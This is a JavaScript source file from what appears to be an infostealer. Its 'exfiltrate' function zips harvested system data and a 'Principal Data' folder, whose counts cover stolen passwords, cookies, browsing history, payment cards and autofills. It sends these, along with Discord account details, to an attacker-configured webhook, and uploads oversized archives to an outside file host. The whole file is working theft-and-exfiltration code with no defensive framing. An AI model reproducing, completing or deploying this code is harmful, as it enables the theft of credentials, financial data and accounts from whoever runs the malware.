import fs from "fs-extra";
import path from "path";
import AdmZip from "adm-zip";
import config from "../config.js";
import { OUT, stats, rid, log } from "./util.js";
import { uploadAny } from "./upload.js";
import { systemEmbed, accountEmbed, hqEmbeds, dataEmbed } from "./embed.js";

function zipDir(dir) {
  const zip = new AdmZip();
  const root = path.join(OUT, dir);
  if (!fs.existsSync(root)) return zip.toBuffer();
  const walk = (d) => {
    for (const e of fs.readdirSync(d, { withFileTypes: true })) {
      const p = path.join(d, e.name);
      if (e.isDirectory()) walk(p);
      else zip.addLocalFile(p, path.dirname(path.relative(root, p)));
    }
  };
  walk(root);
  return zip.toBuffer();
}

async function send(embeds, file) {
  const fd = new FormData();
  if (file) fd.append("file", new Blob([file.buf], { type: "application/zip" }), file.name);
  fd.append("payload_json", JSON.stringify({ embeds }));
  const r = await fetch(config.webhook, { method: "POST", body: fd });
  if (!r.ok) {
    const body = await r.text().catch(() => "");
    throw new Error(`${r.status} ${body}`.replace(/\s+/g, " ").slice(0, 300));
  }
}

async function sendLarge(embed, name, buf) {
  if (!config.alwaysUpload && buf.length <= config.webhookLimit) {
    try {
      await send([embed], { name, buf });
      return;
    } catch (e) {
      log(`attach ${name}: ${e.message}`);
    }
  }

  const raw = await uploadAny(buf);
  const url = (raw?.match(/https?:\/\/\S+/) || [])[0] || null;
  const host = url ? new URL(url).hostname.replace(/^www\./, "") : null;

  embed.fields = [
    ...(embed.fields ?? []),
    {
      name: host ? `📦 Download · ${host}` : "📦 Download",
      value: url ? `[Download Here](${url})` : "upload failed",
      inline: false
    }
  ];
  await send([embed]);
}

export async function exfiltrate(discords) {
  const id = rid(6);
  const list = Array.isArray(discords) ? discords : discords ? [discords] : [];

  try {
    await sendLarge(systemEmbed(), `${config.prefix}_SysDump_${id}.zip`, zipDir("sys"));
  } catch (e) {
    log(`sysdump: ${e.message}`);
  }

  for (const d of list) {
    await send([accountEmbed(d)]).catch((e) => log(`account ${d.username}: ${e.message}`));
    try {
      for (const e of hqEmbeds(d)) await send([e]).catch((x) => log(`hq: ${x.message}`));
    } catch (e) {
      log(`hq: ${e.message}`);
    }
    await new Promise((r) => setTimeout(r, 400));
  }

  const dataName = `${config.prefix}_Data_${id}.zip`;
  const dataBuf = zipDir("Principal Data");
  const summary = Object.entries(stats)
    .filter(([k]) => ["passwords", "cookies", "history", "cards", "autofills"].includes(k))
    .map(([k, v]) => `${k}: ${v}`)
    .join(" · ");

  try {
    await sendLarge(dataEmbed(dataName, dataBuf.length, summary), dataName, dataBuf);
  } catch (e) {
    log(`data: ${e.message}`);
  }
}